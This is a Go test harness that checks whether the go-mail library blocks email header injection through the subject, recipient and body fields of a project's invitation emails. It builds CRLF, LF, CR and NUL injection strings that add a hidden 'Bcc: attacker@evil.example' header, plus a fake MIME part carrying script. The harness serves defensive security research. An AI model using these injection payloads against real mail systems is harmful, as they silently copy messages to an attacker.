// Manual investigation harness for go-mail v0.8.1 header-injection research.
// Not part of the fuzz target; run standalone to inspect raw serialized output
// for each untrusted-data injection point identified in Keyorix's
// internal/delivery/smtp.go and internal/notifychan/email.go.
package main

import (
	"bytes"
	"fmt"
	"strings"

	mail "github.com/wneessen/go-mail"
)

const marker = "X-Injected-Marker"

func section(title string) {
	fmt.Println()
	fmt.Println(strings.Repeat("=", 78))
	fmt.Println(title)
	fmt.Println(strings.Repeat("=", 78))
}

// renderSubject mirrors internal/delivery/smtp.go's buildMessage/subjectFor path:
// msg.From(cfg.From) -> msg.To(req.RecipientEmail) -> msg.Subject(subjectFor(req))
// -> msg.SetBodyString(plain) -> msg.AddAlternativeString(html).
func renderSubject(subject string) (string, error) {
	msg := mail.NewMsg()
	if err := msg.From("noreply@keyorix.example"); err != nil {
		return "", fmt.Errorf("From: %w", err)
	}
	if err := msg.To("victim@example.com"); err != nil {
		return "", fmt.Errorf("To: %w", err)
	}
	msg.Subject(subject)
	msg.SetBodyString(mail.TypeTextPlain, "plain body\n")
	msg.AddAlternativeString(mail.TypeTextHTML, "<p>html body</p>")

	var buf bytes.Buffer
	if _, err := msg.WriteTo(&buf); err != nil {
		return "", fmt.Errorf("WriteTo: %w", err)
	}
	return buf.String(), nil
}

// renderTo mirrors the msg.To(req.RecipientEmail) call directly.
func renderTo(recipient string) (string, error) {
	msg := mail.NewMsg()
	if err := msg.From("noreply@keyorix.example"); err != nil {
		return "", fmt.Errorf("From: %w", err)
	}
	if err := msg.To(recipient); err != nil {
		return "", fmt.Errorf("To: %w", err)
	}
	msg.Subject("Set up your Keyorix access")
	msg.SetBodyString(mail.TypeTextPlain, "plain body\n")

	var buf bytes.Buffer
	if _, err := msg.WriteTo(&buf); err != nil {
		return "", fmt.Errorf("WriteTo: %w", err)
	}
	return buf.String(), nil
}

// renderBody mirrors internal/delivery/smtp.go's renderBody: greetName / message
// interpolated into the plaintext body via fmt.Fprintf (no escaping at all — only
// the HTML alternative uses html.EscapeString).
func renderBody(displayName, assignmentSummary, message, link string) (string, error) {
	msg := mail.NewMsg()
	if err := msg.From("noreply@keyorix.example"); err != nil {
		return "", fmt.Errorf("From: %w", err)
	}
	if err := msg.To("victim@example.com"); err != nil {
		return "", fmt.Errorf("To: %w", err)
	}
	msg.Subject("Set up your Keyorix access")

	greetName := displayName
	if greetName == "" {
		greetName = "there"
	}
	var p strings.Builder
	fmt.Fprintf(&p, "Hi %s,\n\n", greetName)
	fmt.Fprintf(&p, "You've been given access to Keyorix.\n\n")
	if assignmentSummary != "" {
		fmt.Fprintf(&p, "Your access: %s\n\n", assignmentSummary)
	}
	if message != "" {
		fmt.Fprintf(&p, "Note from the sender:\n%s\n\n", message)
	}
	p.WriteString("To set your password and finish setup, open this single-use link:\n")
	fmt.Fprintf(&p, "%s\n\n", link)

	msg.SetBodyString(mail.TypeTextPlain, p.String())

	var buf bytes.Buffer
	if _, err := msg.WriteTo(&buf); err != nil {
		return "", fmt.Errorf("WriteTo: %w", err)
	}
	return buf.String(), nil
}

// topLevelHeaderLines returns any UNFOLDED logical header line, from the
// message's top-level header block only (before the first blank line), whose
// header NAME is `marker` (a genuinely separate injected header) — as opposed
// to `marker` merely appearing as readable text inside the VALUE of a
// legitimate folded/RFC2047-encoded header (e.g. Subject's continuation
// lines, which start with whitespace and belong to the Subject header, not a
// new header). RFC 5322 folding: a continuation line starts with SP/TAB and
// belongs to the previous logical header; a new logical header starts at a
// line with no leading whitespace containing "name:".
func topLevelHeaderLines(raw string) []string {
	idx := strings.Index(raw, "\r\n\r\n")
	headerSection := raw
	if idx >= 0 {
		headerSection = raw[:idx]
	}
	lines := strings.Split(headerSection, "\r\n")
	var logical []string
	for _, line := range lines {
		if len(line) > 0 && (line[0] == ' ' || line[0] == '\t') && len(logical) > 0 {
			// Folded continuation of the previous logical header.
			logical[len(logical)-1] += " " + strings.TrimSpace(line)
			continue
		}
		logical = append(logical, line)
	}
	var hits []string
	for _, line := range logical {
		if strings.HasPrefix(line, marker+":") {
			hits = append(hits, line)
		}
	}
	return hits
}

func report(label, raw string, err error) {
	section(label)
	if err != nil {
		fmt.Printf("go-mail call REJECTED input: %v\n", err)
		fmt.Println("=> injection point CLOSED (library refused to build the message)")
		return
	}
	fmt.Println("--- raw serialized message (may be truncated for display; detection runs on full raw) ---")
	if len(raw) > 2000 {
		fmt.Println(raw[:1000])
		fmt.Printf("... [%d bytes elided] ...\n", len(raw)-2000)
		fmt.Println(raw[len(raw)-1000:])
	} else {
		fmt.Println(raw)
	}
	fmt.Println("--- end raw message ---")
	hits := topLevelHeaderLines(raw)
	if len(hits) > 0 {
		fmt.Printf("INJECTION SUCCEEDED: marker found as top-level header line(s): %v\n", hits)
	} else if strings.Contains(raw, marker) {
		fmt.Println("marker present in output but NOT as a top-level header line (neutralized: encoded/escaped/body-confined)")
	} else {
		fmt.Println("marker absent entirely from output")
	}
}

func main() {
	fmt.Println("go-mail v0.8.1 header-injection manual investigation")

	// --- Positive control ---
	section("POSITIVE CONTROL: normal valid message")
	raw, err := renderSubject("Set up your Keyorix access")
	if err != nil {
		fmt.Printf("UNEXPECTED ERROR on valid input: %v\n", err)
	} else {
		fmt.Println(raw)
	}

	crlfHeader := marker + ": injected\r\nBcc: attacker@evil.example"

	// --- Subject injection attempts (smtp.go subjectFor / notifychan renderEmail) ---
	raw, err = renderSubject("Set up your Keyorix access\r\n" + crlfHeader)
	report("SUBJECT: literal CRLF + fake header", raw, err)

	raw, err = renderSubject("Set up your Keyorix access\n" + marker + ": injected\nBcc: attacker@evil.example")
	report("SUBJECT: bare LF + fake header", raw, err)

	raw, err = renderSubject("Set up your Keyorix access\r" + marker + ": injected\rBcc: attacker@evil.example")
	report("SUBJECT: bare CR + fake header", raw, err)

	raw, err = renderSubject("Set up your Keyorix access\x00" + marker + ": injected")
	report("SUBJECT: NUL byte + fake header", raw, err)

	raw, err = renderSubject("Set up your Keyorix access " + strings.Repeat("A", 10000) + "\r\n" + crlfHeader)
	report("SUBJECT: very long string + CRLF + fake header (folding edge case)", raw, err)

	raw, err = renderSubject("Sujet accentué éàü 日本語 \r\n" + crlfHeader)
	report("SUBJECT: non-ASCII UTF-8 + CRLF + fake header (RFC2047 interaction)", raw, err)

	// Obfuscated variants: whitespace/encoded padding around the CRLF.
	raw, err = renderSubject("Set up your Keyorix access\r\n \r\n" + crlfHeader)
	report("SUBJECT: CRLF+space(WSP)+CRLF (RFC5322 folding-whitespace-mimicking) + fake header", raw, err)

	// --- To/recipient address injection ---
	raw, err = renderTo("victim@example.com\r\n" + crlfHeader)
	report("TO: recipient address + literal CRLF + fake header", raw, err)

	raw, err = renderTo("victim@example.com\n" + marker + ": injected\nBcc: attacker@evil.example")
	report("TO: recipient address + bare LF + fake header", raw, err)

	raw, err = renderTo("\"" + marker + ": injected\r\nBcc: attacker@evil.example\"@example.com")
	report("TO: CRLF+header embedded inside quoted local-part", raw, err)

	raw, err = renderTo("victim@example.com\x00")
	report("TO: recipient address + NUL byte", raw, err)

	// --- Body injection attempts (renderBody: displayName/assignmentSummary/message/link) ---
	raw, err = renderBody("Alice\r\n\r\n"+crlfHeader, "", "", "https://example.com/setup/abc")
	report("BODY displayName: CRLF CRLF (blank-line) + fake header, attempting to escape into a new header block", raw, err)

	raw, err = renderBody("Alice", "Owner\r\n\r\n"+crlfHeader, "", "https://example.com/setup/abc")
	report("BODY assignmentSummary: CRLF CRLF + fake header", raw, err)

	raw, err = renderBody("Alice", "", "hello\r\n\r\n"+crlfHeader, "https://example.com/setup/abc")
	report("BODY message: CRLF CRLF + fake header", raw, err)

	raw, err = renderBody("Alice", "", "", "https://example.com/setup/abc\r\n\r\n"+crlfHeader)
	report("BODY link: CRLF CRLF + fake header", raw, err)

	// MIME boundary confusion attempt: message content contains something that
	// looks like a MIME boundary marker.
	raw, err = renderBody("Alice", "", "--BOUNDARY_GUESS--\r\nContent-Type: text/html\r\n\r\n<script>evil</script>", "https://example.com/setup/abc")
	report("BODY message: fake MIME boundary/part injection attempt", raw, err)

	// --- Detector mutation-kill / positive-control check ---
	// None of the above should ever report INJECTION SUCCEEDED against a
	// correctly-behaving library+detector pair. To prove the detector itself
	// is capable of firing true (not just silent), deliberately construct a
	// message using SetGenHeaderPreformatted -- go-mail's own documented
	// escape hatch that explicitly SKIPS its normal encoding/escaping ("the
	// user is responsible for the formatting... we cannot guarantee any
	// compliance with RFC 2822") -- with a raw CRLF+fake-header value. This is
	// not a real keyorix call site (keyorix never calls it), it exists purely
	// to demonstrate the detector correctly identifies a genuine injection
	// when one is actually present.
	section("DETECTOR SELF-TEST (not a real keyorix call site): SetGenHeaderPreformatted with raw CRLF")
	{
		msg := mail.NewMsg()
		_ = msg.From("noreply@keyorix.example")
		_ = msg.To("victim@example.com")
		msg.SetGenHeaderPreformatted(mail.HeaderSubject, "Set up your Keyorix access\r\n"+crlfHeader)
		msg.SetBodyString(mail.TypeTextPlain, "plain body\n")
		var buf bytes.Buffer
		_, werr := msg.WriteTo(&buf)
		report("SetGenHeaderPreformatted CRLF (expect detector to catch this)", buf.String(), werr)
	}
}
